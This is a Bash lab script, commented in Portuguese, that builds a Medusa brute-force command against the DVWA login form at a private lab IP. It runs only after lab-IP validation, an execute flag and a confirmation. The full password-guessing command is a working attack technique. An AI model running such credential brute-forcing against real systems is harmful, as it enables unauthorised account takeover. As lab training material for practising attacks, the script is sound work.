#!/usr/bin/env bash
# Cenário 2 - Automação de tentativas no formulário web do DVWA.
# O módulo web-form injeta o usuário no primeiro campo vazio do FORM-DATA
# e a senha no segundo. Sem --executar, apenas exibe o comando.
# Veja docs/03-cenario-dvwa.md.
set -euo pipefail
cd "$(dirname "$0")/.."
source scripts/lib_lab.sh

IP_ALVO="${IP_ALVO:-192.168.56.101}"
validar_ip_do_lab "$IP_ALVO"

COMANDO=(
  medusa
  -h "$IP_ALVO"
  -u admin
  -P wordlists/passwords-lab.txt
  -M web-form
  -m 'FORM:/dvwa/login.php'
  -m 'DENY-SIGNAL:Login failed'
  -m 'FORM-DATA:post?username=&password=&Login=Login'
  -t 4
  -f
  -O evidencias/medusa-dvwa.log
)

echo "Comando do cenário DVWA:"
printf '%q ' "${COMANDO[@]}"
echo

if quer_executar "${1:-}" && exigir_confirmacao; then
  mkdir -p evidencias
  "${COMANDO[@]}"
fi
